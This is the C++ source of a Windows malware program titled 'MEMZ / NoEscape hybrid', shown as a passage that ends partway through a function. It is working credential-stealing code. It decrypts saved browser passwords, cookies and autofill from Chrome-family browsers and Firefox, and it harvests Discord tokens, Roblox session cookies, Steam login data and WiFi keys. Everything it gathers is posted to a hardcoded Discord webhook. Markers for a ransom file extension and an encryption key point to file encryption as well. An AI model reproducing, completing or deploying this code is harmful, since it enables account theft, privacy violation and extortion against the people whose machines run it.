// ============================================================
//  troll.cpp - MEMZ / NoEscape hybrid, x64
// ============================================================
#define UNICODE
#define _UNICODE
#define _WIN32_WINNT 0x0A00
#define WINVER 0x0A00
#define NTDDI_VERSION 0x0A000000
#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <mmsystem.h>
#include <vfw.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <shellapi.h>
#include <lm.h>
#include <string>
#include <vector>
#include <set>
#include <algorithm>
#include <cstdio>
#include <cstdarg>
#include <cstdlib>

#pragma comment(lib,"user32.lib")
#pragma comment(lib,"gdi32.lib")
#pragma comment(lib,"winhttp.lib")
#pragma comment(lib,"bcrypt.lib")
#pragma comment(lib,"crypt32.lib")
#pragma comment(lib,"shell32.lib")
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"winmm.lib")
#pragma comment(lib,"ole32.lib")
#pragma comment(lib,"vfw32.lib")
#pragma comment(lib,"netapi32.lib")

using namespace std;

static const wchar_t* WEBHOOK =
L"https://discord.com/api/webhooks/1581315147379515394/cq_aE8xmRuFOB3sf7VfSEuKyKuPflyLkFXxXx6Csder-vVtIkNpoE59NhA2UnkAVZiYP";

#define MAX_FILE  (25u*1024*1024)
#define HARD_CAP  (170000ULL)
#define ENC_WAIT  (200000ULL)
#define MIN_MELT  (22000ULL)
#define EXT       L".GETFUCKED"
#define PASS      L"GetFucked"

static string  g_report, g_log, g_keyHex, g_ip, g_geo, g_pc;
static BYTE    g_key[32];
static volatile bool g_meltStop=false;
static volatile bool g_encDone=false;
static volatile LONG g_count=0;
static HWND    g_taskbar=NULL;
static wstring g_state, g_dir, g_startup, g_docs;
static vector<wstring> g_made;
static ULONGLONG g_meltStart=0;
static ULONGLONG g_lastFlush=0;

static bool WriteAll(const wstring& p,const BYTE* d,DWORD n);
static bool IsElevated();

// ---------- logging ----------
static void FlushLog(){
    wchar_t t[MAX_PATH]={0}; GetTempPathW(MAX_PATH,t);
    wstring p=wstring(t)+L"~ns_enc.log";
    WriteAll(p,(const BYTE*)g_log.data(),(DWORD)g_log.size());
}

static void Log(const char* f,...){
    char b[700]; va_list a; va_start(a,f);
    int n=vsnprintf(b,700,f,a); va_end(a);
    if(n<=0) return;
    char ts[32];
    SYSTEMTIME st; GetLocalTime(&st);
    sprintf(ts,"%02d:%02d:%02d ",st.wHour,st.wMinute,st.wSecond);
    g_log+=ts;
    g_log.append(b,(size_t)n);
    g_log+="\n";
    if(g_log.size()>400000) g_log.erase(0,100000);
    ULONGLONG now=GetTickCount64();
    if(now-g_lastFlush>600){ g_lastFlush=now; FlushLog(); }
}

static void Rb(BYTE* p,size_t n){ BCryptGenRandom(NULL,p,(ULONG)n,BCRYPT_USE_SYSTEM_PREFERRED_RNG); }

static bool Sha256(const BYTE* in,DWORD n,BYTE out[32]){
    BCRYPT_ALG_HANDLE h; DWORD cb=0,sz=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_SHA256_ALGORITHM,NULL,0)) return false;
    if(BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    vector<BYTE> obj(cb); BCRYPT_HASH_HANDLE hh;
    if(BCryptCreateHash(h,&hh,obj.data(),cb,NULL,0,0)){ BCryptCloseAlgorithmProvider(h,0); return false; }
    BCryptHashData(hh,(PUCHAR)in,n,0);
    BCryptFinishHash(hh,out,32,0);
    BCryptDestroyHash(hh); BCryptCloseAlgorithmProvider(h,0);
    return true;
}

static bool Sha1(const BYTE* in,DWORD n,vector<BYTE>& out){
    BCRYPT_ALG_HANDLE h; DWORD cb=0,sz=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_SHA1_ALGORITHM,NULL,0)) return false;
    if(BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    vector<BYTE> obj(cb); BCRYPT_HASH_HANDLE hh;
    if(BCryptCreateHash(h,&hh,obj.data(),cb,NULL,0,0)){ BCryptCloseAlgorithmProvider(h,0); return false; }
    BCryptHashData(hh,(PUCHAR)in,n,0);
    out.resize(20);
    BCryptFinishHash(hh,out.data(),20,0);
    BCryptDestroyHash(hh); BCryptCloseAlgorithmProvider(h,0);
    return true;
}

static bool Pbkdf2Sha1(const BYTE* pwd,DWORD pl,const BYTE* salt,DWORD sl,vector<BYTE>& out){
    BCRYPT_ALG_HANDLE h;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_SHA1_ALGORITHM,NULL,BCRYPT_ALG_HANDLE_HMAC_FLAG))
        return false;
    out.resize(32);
    NTSTATUS st=BCryptDeriveKeyPBKDF2(h,(PUCHAR)pwd,pl,(PUCHAR)salt,sl,1,
        out.data(),32,0);
    BCryptCloseAlgorithmProvider(h,0);
    return st==0;
}

static wstring Expand(const wchar_t* p){
    wchar_t b[MAX_PATH*2]={0};
    ExpandEnvironmentStringsW(p,b,MAX_PATH*2);
    return wstring(b);
}

static string Narrow(const wstring& w){
    if(w.empty()) return "";
    int n=WideCharToMultiByte(CP_ACP,0,w.c_str(),(int)w.size(),NULL,0,NULL,NULL);
    string s(n,'\0');
    WideCharToMultiByte(CP_ACP,0,w.c_str(),(int)w.size(),&s[0],n,NULL,NULL);
    return s;
}

static bool ReadAll(const wstring& p,vector<BYTE>& out){
    HANDLE h=CreateFileW(p.c_str(),GENERIC_READ,
        FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE,NULL,OPEN_EXISTING,0,NULL);
    if(h==INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz;
    if(!GetFileSizeEx(h,&sz)||sz.QuadPart>200LL*1024*1024){ CloseHandle(h); return false; }
    out.resize((size_t)sz.QuadPart);
    DWORD rd=0; BOOL ok=ReadFile(h,out.data(),(DWORD)out.size(),&rd,NULL);
    CloseHandle(h); if(!ok) return false;
    out.resize(rd); return true;
}

static bool ReadCopy(const wstring& p,vector<BYTE>& out){
    if(ReadAll(p,out)) return true;
    for(int i=0;i<5;i++){
        wchar_t t[MAX_PATH]={0}; GetTempPathW(MAX_PATH,t);
        wstring tmp=wstring(t)+L"~c"+to_wstring(GetTickCount64())+L"_"+to_wstring(i)+L".tmp";
        if(CopyFileW(p.c_str(),tmp.c_str(),FALSE)){
            bool ok=ReadAll(tmp,out);
            DeleteFileW(tmp.c_str());
            if(ok) return true;
        }
        Sleep(120);
    }
    return false;
}

static bool WriteAll(const wstring& p,const BYTE* d,DWORD n){
    HANDLE h=CreateFileW(p.c_str(),GENERIC_WRITE,0,NULL,CREATE_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL);
    if(h==INVALID_HANDLE_VALUE) return false;
    DWORD w=0; BOOL ok=WriteFile(h,d,n,&w,NULL);
    CloseHandle(h); return ok&&w==n;
}

static string JStr(const string& s){
    string o="\"";
    for(char c: s){
        if(c=='"') o+="\\\"";
        else if(c=='\\') o+="\\\\";
        else if(c=='\n') o+="\\n";
        else if(c=='\r') o+="";
        else if((unsigned char)c<0x20) o+=' ';
        else o+=c;
    }
    return o+"\"";
}

static DWORD PostRaw(const BYTE* data,DWORD len,const wstring& ctype){
    wstring u(WEBHOOK);
    size_t s=u.find(L"://"); if(s==wstring::npos) return 0;
    size_t sl=u.find(L'/',s+3); if(sl==wstring::npos) return 0;
    wstring host=u.substr(s+3,sl-s-3), path=u.substr(sl);
    HINTERNET hs=WinHttpOpen(L"Mozilla/5.0",WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,NULL,NULL,0);
    if(!hs) return 0;
    WinHttpSetTimeouts(hs,20000,20000,20000,20000);
    HINTERNET hc=WinHttpConnect(hs,host.c_str(),INTERNET_DEFAULT_HTTPS_PORT,0);
    HINTERNET hr=WinHttpOpenRequest(hc,L"POST",path.c_str(),NULL,NULL,NULL,WINHTTP_FLAG_SECURE);
    wstring hdr=L"Content-Type: "+ctype+L"\r\n";
    WinHttpSendRequest(hr,hdr.c_str(),-1,(LPVOID)data,len,len,0);
    DWORD code=0,cl=sizeof(code);
    WinHttpReceiveResponse(hr,NULL);
    WinHttpQueryHeaders(hr,WINHTTP_QUERY_STATUS_CODE|WINHTTP_QUERY_FLAG_NUMBER,
        NULL,&code,&cl,NULL);
    WinHttpCloseHandle(hr); WinHttpCloseHandle(hc); WinHttpCloseHandle(hs);
    return code;
}

static void Post(const string& msg){
    string body="{\"content\":"+JStr(msg)+"}";
    DWORD c=PostRaw((const BYTE*)body.data(),(DWORD)body.size(),L"application/json");
    if(c!=200&&c!=204) Log("POST status %lu",(unsigned long)c);
}

static void PostLog(const string& tag){
    string tail=g_log.size()>900?g_log.substr(g_log.size()-900):g_log;
    Post("["+tag+"]\n```\n"+tail+"\n```");
}

static bool PostFile(const string& content,const wstring& file,const string& fname){
    vector<BYTE> data;
    if(!ReadAll(file,data)){ Log("zip unreadable"); Post(content); return false; }
    string b="----ns"+to_string(GetTickCount64());
    string head=
        "--"+b+"\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n"
        "Content-Type: application/json\r\n\r\n"
        "{\"content\":"+JStr(content)+"}\r\n"
        "--"+b+"\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
        +fname+"\"\r\nContent-Type: application/zip\r\n\r\n";
    string tail="\r\n--"+b+"--\r\n";
    vector<BYTE> full;
    full.insert(full.end(),head.begin(),head.end());
    full.insert(full.end(),data.begin(),data.end());
    full.insert(full.end(),tail.begin(),tail.end());
    DWORD c=PostRaw(full.data(),(DWORD)full.size(),
        L"multipart/form-data; boundary="+wstring(b.begin(),b.end()));
    Log("POST zip status %lu size %lu",(unsigned long)c,(unsigned long)full.size());
    return c==200||c==204;
}

static string HttpGet(const wstring& url){
    string r;
    size_t s=url.find(L"://"); if(s==wstring::npos) return r;
    bool tls=(url.substr(0,s)==L"https");
    size_t sl=url.find(L'/',s+3);
    wstring host = sl==wstring::npos ? url.substr(s+3) : url.substr(s+3,sl-s-3);
    wstring path = sl==wstring::npos ? L"/" : url.substr(sl);
    HINTERNET hs=WinHttpOpen(L"Mozilla/5.0",WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,NULL,NULL,0);
    if(!hs) return r;
    WinHttpSetTimeouts(hs,6000,6000,6000,6000);
    HINTERNET hc=WinHttpConnect(hs,host.c_str(),
        tls?INTERNET_DEFAULT_HTTPS_PORT:INTERNET_DEFAULT_HTTP_PORT,0);
    HINTERNET hr=WinHttpOpenRequest(hc,L"GET",path.c_str(),NULL,NULL,NULL,tls?WINHTTP_FLAG_SECURE:0);
    if(WinHttpSendRequest(hr,NULL,0,NULL,0,0,0)&&WinHttpReceiveResponse(hr,NULL)){
        DWORD av=0;
        while(WinHttpQueryDataAvailable(hr,&av)&&av){
            string buf(av,'\0'); DWORD rd=0;
            if(!WinHttpReadData(hr,&buf[0],av,&rd)) break;
            buf.resize(rd); r+=buf;
            if(r.size()>8192) break;
        }
    }
    WinHttpCloseHandle(hr); WinHttpCloseHandle(hc); WinHttpCloseHandle(hs);
    return r;
}

static string JGet(const string& j,const char* k){
    string key=string("\"")+k+"\":\"";
    size_t p=j.find(key); if(p==string::npos) return "";
    p+=key.size(); size_t e=j.find('"',p);
    if(e==string::npos) return "";
    return j.substr(p,e-p);
}

// ---------- crypto ----------
static bool B64Dec(const string& in,vector<BYTE>& out){
    DWORD n=0;
    if(!CryptStringToBinaryA(in.c_str(),(DWORD)in.size(),CRYPT_STRING_BASE64,NULL,&n,NULL,NULL)) return false;
    out.resize(n);
    return CryptStringToBinaryA(in.c_str(),(DWORD)in.size(),CRYPT_STRING_BASE64,out.data(),&n,NULL,NULL)!=0;
}

static string B64Enc(const BYTE* d,DWORD n){
    DWORD c=0;
    if(!CryptBinaryToStringA(d,n,CRYPT_STRING_BASE64,NULL,&c)) return "";
    string s(c,'\0');
    if(!CryptBinaryToStringA(d,n,CRYPT_STRING_BASE64,&s[0],&c)) return "";
    s.resize(c);
    while(!s.empty()&&(s.back()=='\r'||s.back()=='\n')) s.pop_back();
    return s;
}

static bool DpapiDec(const BYTE* in,DWORD n,vector<BYTE>& out){
    DATA_BLOB di{(DWORD)n,(BYTE*)in}, dout{0,0};
    if(!CryptUnprotectData(&di,NULL,NULL,NULL,NULL,0,&dout)) return false;
    out.assign(dout.pbData,dout.pbData+dout.cbData);
    LocalFree(dout.pbData);
    return true;
}

static bool AesCbc(BYTE* key,BYTE ivIn[16],BYTE* d,DWORD n,bool enc,vector<BYTE>& out){
    BCRYPT_ALG_HANDLE h; BCRYPT_KEY_HANDLE hk; DWORD cb=0,sz=0,need=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_AES_ALGORITHM,NULL,0)) return false;
    if(BCryptSetProperty(h,BCRYPT_CHAINING_MODE,(PUCHAR)BCRYPT_CHAIN_MODE_CBC,
        sizeof(BCRYPT_CHAIN_MODE_CBC),0)){ BCryptCloseAlgorithmProvider(h,0); return false; }
    if(BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    vector<BYTE> obj(cb);
    if(BCryptGenerateSymmetricKey(h,&hk,obj.data(),cb,key,32,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    BYTE iv[16]; memcpy(iv,ivIn,16);
    out.resize(n+64);
    NTSTATUS st;
    if(enc) st=BCryptEncrypt(hk,d,n,NULL,iv,16,out.data(),(ULONG)out.size(),&need,BCRYPT_BLOCK_PADDING);
    else    st=BCryptDecrypt(hk,d,n,NULL,iv,16,out.data(),(ULONG)out.size(),&need,BCRYPT_BLOCK_PADDING);
    BCryptDestroyKey(hk); BCryptCloseAlgorithmProvider(h,0);
    if(st) return false;
    out.resize(need); return true;
}

static bool GcmDec(BYTE* key,BYTE* nonce,BYTE* ct,DWORD n,vector<BYTE>& out){
    if(n<16) return false;
    DWORD dl=n-16;
    BCRYPT_ALG_HANDLE h; BCRYPT_KEY_HANDLE hk; DWORD cb=0,sz=0,need=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_AES_ALGORITHM,NULL,0)) return false;
    if(BCryptSetProperty(h,BCRYPT_CHAINING_MODE,(PUCHAR)BCRYPT_CHAIN_MODE_GCM,
        sizeof(BCRYPT_CHAIN_MODE_GCM),0)){ BCryptCloseAlgorithmProvider(h,0); return false; }
    if(BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    vector<BYTE> obj(cb);
    if(BCryptGenerateSymmetricKey(h,&hk,obj.data(),cb,key,32,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
    BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce=nonce; ai.cbNonce=12;
    ai.pbTag=ct+dl;   ai.cbTag=16;
    out.resize(dl+16);
    NTSTATUS st=BCryptDecrypt(hk,ct,dl,&ai,NULL,0,out.data(),(ULONG)out.size(),&need,0);
    BCryptDestroyKey(hk); BCryptCloseAlgorithmProvider(h,0);
    if(st) return false;
    out.resize(need); return true;
}

static bool GcmGuess(BYTE* key,BYTE* nonce,BYTE* ct,DWORD avail,vector<BYTE>& out){
    DWORD hi=avail>120?120:avail;
    for(DWORD l=16;l<=hi;l++) if(GcmDec(key,nonce,ct,l,out)) return true;
    return false;
}

// ---------- scanners ----------
static inline bool Tc(unsigned char c){ return isalnum(c)||c=='-'||c=='_'; }

static string RunBefore(const vector<BYTE>& b,size_t off,bool url){
    string r; size_t i=off;
    while(i>0&&off-i<400){
        i--;
        if(b[i]<0x20||b[i]>0x7e) break;
        r.insert(r.begin(),(char)b[i]);
    }
    size_t p;
    if(url){ if((p=r.rfind("http"))!=string::npos) return r.substr(p); return ""; }
    if((p=r.rfind('\x01'))!=string::npos) r=r.substr(p+1);
    if(r.size()>64) r=r.substr(r.size()-64);
    return r;
}

static string RunAfter(const vector<BYTE>& b,size_t off){
    string r; size_t i=off;
    while(i<b.size()&&i-off<220){
        unsigned char c=b[i];
        if(c<0x20||c>0x7e||c=='"'||c=='\\') break;
        r+=(char)c; i++;
    }
    return r;
}

static void ScanTokens(const vector<BYTE>& b,set<string>& out){
    string s((char*)b.data(),b.size());
    for(size_t i=0;i+32<s.size();i++){
        size_t a=i;
        while(a<s.size()&&Tc((unsigned char)s[a])) a++;
        size_t l1=a-i;
        if(l1<24||l1>30) continue;
        if(a>=s.size()||s[a]!='.') continue;
        size_t bs=a+1,bb=bs;
        while(bb<s.size()&&Tc((unsigned char)s[bb])) bb++;
        size_t l2=bb-bs;
        if(l2<5||l2>10) continue;
        if(bb>=s.size()||s[bb]!='.') continue;
        size_t cs=bb+1,cc=cs;
        while(cc<s.size()&&Tc((unsigned char)s[cc])) cc++;
        size_t l3=cc-cs;
        if(l3<25||l3>120) continue;
        out.insert(s.substr(i,cc-i)); i=cc;
    }
    size_t p=0;
    while((p=s.find("mfa.",p))!=string::npos){
        size_t e=p+4;
        while(e<s.size()&&Tc((unsigned char)s[e])) e++;
        if(e-(p+4)>=80) out.insert(s.substr(p,e-p));
        p=e+1;
    }
    p=0;
    while((p=s.find("dQw4w9WgXcQ:",p))!=string::npos){
        size_t e=p+12;
        while(e<s.size()&&(isalnum((unsigned char)s[e])||s[e]=='/'||s[e]=='+'||s[e]=='=')) e++;
        if(e-(p+12)>40) out.insert("\x02"+s.substr(p+12,e-(p+12)));
        p=e+1;
    }
}

// ---------- browsers ----------
struct BROWSER{ const wchar_t* path; const char* name; };
static BROWSER g_browsers[]={
    {L"%LOCALAPPDATA%\\Google\\Chrome\\User Data","Chrome"},
    {L"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data","Edge"},
    {L"%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data","Brave"},
    {L"%LOCALAPPDATA%\\Vivaldi\\User Data","Vivaldi"},
    {L"%LOCALAPPDATA%\\Opera Software\\Opera Stable","Opera"},
};

static bool ChromeKey(const wstring& root,BYTE key[32]){
    vector<BYTE> ls;
    if(!ReadCopy(root+L"\\Local State",ls)){ Log("LocalState FAIL %s",Narrow(root).c_str()); return false; }
    string s((char*)ls.data(),ls.size());
    size_t p=s.find("\"encrypted_key\":\"");
    if(p==string::npos){ Log("encrypted_key MISSING %s",Narrow(root).c_str()); return false; }
    p+=17; size_t e=s.find('"',p);
    if(e==string::npos) return false;
    vector<BYTE> raw;
    if(!B64Dec(s.substr(p,e-p),raw)||raw.size()<10){ Log("b64 FAIL %s",Narrow(root).c_str()); return false; }
    vector<BYTE> plain;
    if(!DpapiDec(raw.data()+5,(DWORD)raw.size()-5,plain)){
        Log("DPAPI FAIL %s (other account?)",Narrow(root).c_str()); return false;
    }
    if(plain.size()<32) return false;
    memcpy(key,plain.data(),32);
    return true;
}

static void ScanRows(const wstring& file,BYTE* key,const char* label,const char* bname,int cap){
    vector<BYTE> b;
    if(!ReadCopy(file,b)||b.size()<32){ Log("%s %s unreadable",bname,label); return; }
    int n=0;
    for(size_t i=0;i+30<b.size()&&n<cap;i++){
        if(b[i]!='v'||b[i+1]!='1'||(b[i+2]!='0'&&b[i+2]!='1')) continue;
        BYTE* nonce=b.data()+i+3;
        BYTE* ct=b.data()+i+15;
        DWORD avail=(DWORD)(b.size()-(i+15));
        if(avail<32) break;
        vector<BYTE> plain;
        if(!GcmGuess(key,nonce,ct,avail,plain)) continue;
        string host=RunBefore(b,i,true);
        string user=RunAfter(b,i+15+plain.size());
        string val((char*)plain.data(),plain.size());
        for(char& c: val) if(c<0x20||c>0x7e) c='?';
        g_report+=string("[")+bname+"/"+label+"] "+host+" | "+user+" | "+val.substr(0,140)+"\n";
        n++; i+=15+plain.size();
    }
    Log("%s %s: %d",bname,label,n);
}

static void ScanHistory(const wstring& file,const char* label,const char* bname){
    vector<BYTE> b;
    if(!ReadCopy(file,b)) return;
    string s((char*)b.data(),b.size());
    set<string> seen; int n=0; size_t p=0;
    while((p=s.find("http",p))!=string::npos&&n<50){
        size_t e=p;
        while(e<s.size()&&e-p<300&&s[e]>0x20&&s[e]<0x7f) e++;
        string u=s.substr(p,e-p);
        if(u.size()>12&&seen.insert(u).second){ g_report+=string("[")+bname+"/"+label+"] "+u+"\n"; n++; }
        p=e+1;
    }
    Log("%s %s: %d",bname,label,n);
}

static void DoBrowsers(){
    for(auto& br: g_browsers){
        wstring root=Expand(br.path);
        if(GetFileAttributesW(root.c_str())==INVALID_FILE_ATTRIBUTES) continue;
        BYTE key[32];
        if(!ChromeKey(root,key)) continue;
        for(int p=0;p<8;p++){
            wstring prof = p==0 ? root+L"\\Default" : root+L"\\Profile "+to_wstring(p);
            if(GetFileAttributesW(prof.c_str())==INVALID_FILE_ATTRIBUTES) continue;
            ScanRows(prof+L"\\Login Data",key,"PASS",br.name,120);
            ScanRows(prof+L"\\Login Data For Account",key,"PASS2",br.name,60);
            ScanRows(prof+L"\\Web Data",key,"FILL",br.name,250);
            ScanRows(prof+L"\\Network\\Cookies",key,"COOK",br.name,200);
            ScanRows(prof+L"\\Cookies",key,"COOK2",br.name,100);
            ScanHistory(prof+L"\\History","HIST",br.name);
        }
    }
}

static void DoDiscord(){
    const wchar_t* dirs[]={
        L"%APPDATA%\\discord\\Local Storage\\leveldb",
        L"%APPDATA%\\discordptb\\Local Storage\\leveldb",
        L"%APPDATA%\\discordcanary\\Local Storage\\leveldb",
        L"%APPDATA%\\Vencord\\Local Storage\\leveldb"
    };
    set<string> toks;
    for(auto d: dirs){
        wstring dir=Expand(d);
        WIN32_FIND_DATAW fd;
        HANDLE h=FindFirstFileW((dir+L"\\*").c_str(),&fd);
        if(h==INVALID_HANDLE_VALUE) continue;
        do{
            if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY) continue;
            vector<BYTE> b;
            if(!ReadCopy(dir+L"\\"+fd.cFileName,b)) continue;
            ScanTokens(b,toks);
        }while(FindNextFileW(h,&fd));
        FindClose(h);
    }
    for(auto& t: toks){
        string v=t;
        if(v[0]=='\x02'){
            vector<BYTE> raw,plain;
            if(B64Dec(v.substr(1),raw)&&DpapiDec(raw.data(),(DWORD)raw.size(),plain))
                v.assign((char*)plain.data(),plain.size());
            else continue;
        }
        g_report+="[DISCORD] "+v+"\n";
    }
    Log("discord: %d",(int)toks.size());
}

static void DoRoblox(){
    int n=0;
    HKEY k;
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,
        L"Software\\Roblox\\RobloxStudioBrowser\\roblox.com",0,KEY_READ,&k)){
        for(int i=0;i<24;i++){
            wchar_t nm[256]={0}; DWORD nl=256,ty=0,sz=0;
            if(RegEnumValueW(k,(DWORD)i,nm,&nl,NULL,&ty,NULL,&sz)) break;
            if(_wcsicmp(nm,L".ROBLOSECURITY")) continue;
            vector<BYTE> buf(sz+4);
            if(RegQueryValueExW(k,nm,NULL,&ty,buf.data(),&sz)) break;
            string v((char*)buf.data(),sz);
            size_t p=v.find("COOK::");
            if(p!=string::npos) v=v.substr(p+6);
            while(!v.empty()&&(v.back()==0||v.back()=='>'||v.back()==' ')) v.pop_back();
            if(v.size()>50){ g_report+="[ROBLOX_REG] "+v+"\n"; n++; }
            break;
        }
        RegCloseKey(k);
    }
    wstring f=Expand(L"%LOCALAPPDATA%\\Roblox\\LocalStorage\\robloxcookies.dat");
    vector<BYTE> b;
    if(ReadCopy(f,b)){
        string s((char*)b.data(),b.size());
        size_t p=0;
        while((p=s.find("_|WARNING",p))!=string::npos){
            size_t e=p;
            while(e<s.size()&&e-p<3000&&s[e]>0x20&&s[e]<0x7f) e++;
            if(e-p>100){ g_report+="[ROBLOX] "+s.substr(p,e-p)+"\n"; n++; }
            p=e+1;
        }
        p=0;
        while((p=s.find(".ROBLOSECURITY",p))!=string::npos){
            size_t e=p+15;
            while(e<s.size()&&(s[e]==' '||s[e]=='='||s[e]=='\t')) e++;
            string v=RunAfter(b,e);
            if(v.size()>40){ g_report+="[ROBLOX] "+v+"\n"; n++; }
            p=e+1;
        }
    } else Log("robloxcookies.dat unreadable");
    Log("roblox: %d",n);
}

static bool FfDec(const string& b64,const vector<BYTE>& k1,string& out){
    vector<BYTE> raw;
    if(!B64Dec(b64,raw)||raw.size()<32) return false;
    BYTE iv[16]; memcpy(iv,raw.data(),16);
    vector<BYTE> key;
    if(!Pbkdf2Sha1(k1.data(),(DWORD)k1.size(),iv,16,key)) return false;
    vector<BYTE> ct(raw.begin()+16,raw.end());
    vector<BYTE> pt;
    if(!AesCbc(key.data(),iv,ct.data(),(DWORD)ct.size(),false,pt)) return false;
    out.assign((char*)pt.data(),pt.size());
    return true;
}

static void DoFirefox(){
    wstring base=Expand(L"%APPDATA%\\Mozilla\\Firefox\\Profiles");
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileW((base+L"\\*").c_str(),&fd);
    if(h==INVALID_HANDLE_VALUE){ Log("firefox: no profiles"); return; }
    int np=0;
    do{
        if(!(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY)) continue;
        wstring prof=base+L"\\"+fd.cFileName;
        ScanHistory(prof+L"\\places.sqlite","FFHIST","FF");

        vector<BYTE> db;
        vector<BYTE> gsalt;
        if(ReadCopy(prof+L"\\key4.db",db)){
            string s((char*)db.data(),db.size());
            size_t p=s.find("password");
            if(p!=string::npos){
                size_t q=s.find_first_not_of('\0',p+8);
                if(q!=string::npos&&q+16<=s.size())
                    gsalt.assign(db.begin()+q,db.begin()+q+16);
            }
        }
        vector<BYTE> k1;
        if(gsalt.size()==16) Sha1(gsalt.data(),16,k1);

        vector<BYTE> lj;
        if(!ReadCopy(prof+L"\\logins.json",lj)) continue;
        string js((char*)lj.data(),lj.size());
        size_t p=0;
        while((p=js.find("\"hostname\":\"",p))!=string::npos){
            size_t hs=p+12, he=js.find('"',hs);
            if(he==string::npos) break;
            string host=js.substr(hs,he-hs);
            string user,pass;
            size_t ue=js.find("\"encryptedUsername\":\"",he);
            if(ue!=string::npos&&ue-he<400){
                size_t us=ue+21, uee=js.find('"',us);
                if(uee!=string::npos&&k1.size()==20) FfDec(js.substr(us,uee-us),k1,user);
            }
            size_t pe=js.find("\"encryptedPassword\":\"",he);
            if(pe!=string::npos&&pe-he<800){
                size_t ps2=pe+21, pee=js.find('"',ps2);
                if(pee!=string::npos&&k1.size()==20) FfDec(js.substr(ps2,pee-ps2),k1,pass);
            }
            if(!user.empty()||!pass.empty()){
                g_report+="[FFLOGIN] "+host+" | "+user+" | "+pass+"\n";
                np++;
            }
            p=he+1;
        }
    }while(FindNextFileW(h,&fd));
    FindClose(h);
    Log("firefox logins: %d",np);
}

static void DoSteam(){
    vector<BYTE> b;
    if(ReadAll(Expand(L"%ProgramFiles(x86)%\\Steam\\config\\loginusers.vdf"),b))
        g_report+="[STEAM]\n"+string((char*)b.data(),b.size())+"\n";
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileW(Expand(L"%ProgramFiles(x86)%\\Steam\\config\\ssfn*").c_str(),&fd);
    if(h==INVALID_HANDLE_VALUE) return;
    do{ g_report+="[SSFN] "+Narrow(fd.cFileName)+"\n"; }while(FindNextFileW(h,&fd));
    FindClose(h);
}

static string RunCmd(const wstring& cmd){
    wchar_t t[MAX_PATH]={0}; GetTempPathW(MAX_PATH,t);
    wstring out=wstring(t)+L"~r"+to_wstring(GetTickCount64())+L".txt";
    wstring full=L"cmd.exe /c "+cmd+L" > \""+out+L"\" 2>&1";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    if(CreateProcessW(NULL,(LPWSTR)full.c_str(),NULL,NULL,FALSE,CREATE_NO_WINDOW,NULL,NULL,&si,&pi)){
        WaitForSingleObject(pi.hProcess,20000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    vector<BYTE> b; string r;
    if(ReadAll(out,b)) r.assign((char*)b.data(),b.size());
    DeleteFileW(out.c_str());
    return r;
}

static void DoWiFi(){
    string profs=RunCmd(L"netsh wlan show profiles");
    size_t p=0; int n=0;
    while((p=profs.find("All User Profile",p))!=string::npos){
        size_t c=profs.find(':',p); if(c==string::npos) break;
        size_t e=profs.find('\n',c); if(e==string::npos) break;
        string name=profs.substr(c+1,e-c-1);
        while(!name.empty()&&(name[0]==' '||name[0]=='\r')) name.erase(0,1);
        while(!name.empty()&&(name.back()=='\r'||name.back()==' ')) name.pop_back();
        if(!name.empty()){
            string r=RunCmd(L"netsh wlan show profile name=\""+wstring(name.begin(),name.end())+L"\" key=clear");
            size_t k=r.find("Key Content");
            if(k!=string::npos){
                size_t c2=r.find(':',k), e2=r.find('\n',c2);
                if(c2!=string::npos&&e2!=string::npos){
                    string pw=r.substr(c2+1,e2-c2-1);
                    while(!pw.empty()&&(pw[0]==' '||pw[0]=='\r')) pw.erase(0,1);
                    while(!pw.empty()&&(pw.back()=='\r'||pw.back()==' ')) pw.pop_back();
                    g_report+="[WIFI] "+name+" : "+pw+"\n"; n++;
                }
            }
        }
        p=e+1;
    }
    Log("wifi: %d",n);
}

static void DoSystem(){
    g_report+="[SYS] host="+g_pc+" user="+Narrow(Expand(L"%USERNAME%"))+"\n";
    g_report+="[SYS] ip="+g_ip+" geo="+g_geo+"\n";
    g_report+="[SYS] mac="+RunCmd(L"getmac /fo csv /nh")+"\n";
    g_report+="[SYS] os="+RunCmd(L"ver")+"\n";
    g_report+="[SYS] gpu="+RunCmd(L"wmic path win32_VideoController get name /value")+"\n";
